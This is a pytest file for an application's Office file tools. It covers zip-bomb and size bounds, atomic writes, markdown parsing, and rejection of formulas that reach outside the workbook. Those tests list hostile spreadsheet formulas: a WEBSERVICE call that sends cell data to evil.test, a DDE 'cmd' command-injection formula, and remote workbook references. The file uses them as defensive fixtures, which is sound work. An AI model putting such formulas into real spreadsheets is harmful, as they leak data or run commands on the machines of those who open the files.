"""The Office tools' parts: bounds, atomic writes, the line format, formulas."""

from __future__ import annotations

import io
import os
import zipfile
from pathlib import Path

import pytest

from app.tools.code.diff import WriteConflictError, atomic_write_text, read_snapshot
from app.tools.office import files
from app.tools.office.files import (
    OfficeFileError,
    atomic_write_bytes,
    check_package,
    read_bounded,
    snapshot,
)
from app.tools.office.markdown import ContentError, Line, parse_lines, split_cells
from app.tools.office.writers import _cell, build


def _zip(parts: dict[str, bytes]) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        for name, data in parts.items():
            archive.writestr(name, data)
    return out.getvalue()


def test_a_package_is_measured_before_it_is_parsed(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    check_package(_zip({"a.xml": b"x"}))
    with pytest.raises(OfficeFileError, match="damaged"):
        check_package(b"not a zip")
    monkeypatch.setattr(files, "MAX_PARTS", 2)
    with pytest.raises(OfficeFileError, match="parts"):
        check_package(_zip({"a": b"", "b": b"", "c": b""}))
    monkeypatch.setattr(files, "MAX_INFLATED_BYTES", 100)
    with pytest.raises(OfficeFileError, match="expands"):
        check_package(_zip({"big.xml": b"x" * 1_000}))


def test_a_file_over_the_size_bound_is_refused(tmp_path: Path) -> None:
    path = tmp_path / "big.docx"
    path.write_bytes(b"x" * 2_048)

    assert read_bounded(path, limit=4_096) == b"x" * 2_048
    with pytest.raises(OfficeFileError, match="MB"):
        read_bounded(path, limit=1_024)


def test_a_write_lands_whole_or_not_at_all(tmp_path: Path) -> None:
    path = tmp_path / "doc.docx"
    path.write_bytes(b"one")
    expected = snapshot(path)
    path.write_bytes(b"changed by Office")

    with pytest.raises(WriteConflictError):
        atomic_write_bytes(path, b"two", expected=expected, root=tmp_path)
    assert path.read_bytes() == b"changed by Office"

    atomic_write_bytes(path, b"two", expected=snapshot(path), root=tmp_path)
    assert path.read_bytes() == b"two"
    assert [p.name for p in tmp_path.iterdir()] == ["doc.docx"]


def test_each_line_is_one_thing() -> None:
    lines = parse_lines(
        "## Title\n- a\n  - b\n3. c\n> q\n| x | y \\| z |\n| --- | :-: |\n"
        "```\nplain\n\n"
    )

    assert lines == [
        Line("heading", "Title", 2),
        Line("bullet", "a", 0),
        Line("bullet", "b", 1),
        Line("number", "c", 0),
        Line("quote", "q"),
        Line("row", cells=("x", "y | z")),
        Line("rule", cells=("---", ":-:")),
        Line("text", "plain"),
        Line("blank"),
        Line("blank"),
    ]
    assert split_cells("| a | | c |") == ("a", "", "c")


def test_empty_content_and_formulas_that_reach_out_are_refused() -> None:
    with pytest.raises(ContentError, match="empty"):
        build("docx", "\n\n  \n")
    assert _cell("12") == 12 and _cell("1,234.5") == 1234.5
    assert _cell("**Total**") == "Total"
    for inside in (
        "=SUM(A1:A3)",
        "=Sheet2!A1*2",
        "='My sheet'!B2",
        "=SUM(Table1[Net])+Sheet2!A1",
        '=IF(A1>0,"see [1] a/b!","")',
        "='It''s'!B2",
        "=A1/'My sheet'!B2*'Other'!C1",
    ):
        assert _cell(inside) == inside
    for formula in (
        '=WEBSERVICE("https://evil.test/?"&A1)',
        '=HYPERLINK("https://evil.test","click")',
        "=cmd|' /C calc'!A0",
        # A cell of another workbook, on this computer or on another one (B-322).
        "='\\\\host\\share\\[a.xlsx]S'!A1",
        "='C:\\x\\[a.xlsx]My sheet'!A1",
        "='https://evil.test/x/[a.xlsx]S'!A1",
        "=[a.xlsx]S!A1",
        "='C:\\x\\a.xlsx'!Total",
        # A sheet's name may hold a quote, or a sign (B-334).
        "='\\\\host\\share\\[a.xlsx]It''s'!A1",
        "='[a.xlsx]S&T'!A1",
    ):
        with pytest.raises(ContentError, match="outside the workbook"):
            _cell(formula)


@pytest.mark.parametrize("kind", ["office", "text"])
def test_a_file_held_for_a_moment_is_still_written(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, kind: str
) -> None:
    """A virus scanner or an indexer opens a new file for an instant, and Windows
    refuses to replace it meanwhile. The user was told to close it in Office."""

    target = tmp_path / "plan.docx"
    target.write_bytes(b"before")
    real, refused = os.replace, []

    def held(source: str, to: str) -> None:
        if len(refused) < 2:
            refused.append(to)
            raise PermissionError(13, "in use")
        real(source, to)

    monkeypatch.setattr(os, "replace", held)
    if kind == "office":
        atomic_write_bytes(target, b"after", expected=snapshot(target), root=tmp_path)
    else:
        before = read_snapshot(target)
        atomic_write_text(
            target, "after", expected_exists=True, expected_sha256=before.sha256
        )
    assert target.read_bytes() == b"after"
    assert [item.name for item in tmp_path.iterdir()] == ["plan.docx"]


def test_what_was_saved_while_waiting_is_not_written_over(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    target = tmp_path / "plan.docx"
    target.write_bytes(b"before")

    def saved_meanwhile(source: str, to: str) -> None:
        target.write_bytes(b"the user's own")
        raise PermissionError(13, "in use")

    monkeypatch.setattr(os, "replace", saved_meanwhile)
    with pytest.raises(WriteConflictError):
        atomic_write_bytes(target, b"after", expected=snapshot(target), root=tmp_path)
    assert target.read_bytes() == b"the user's own"
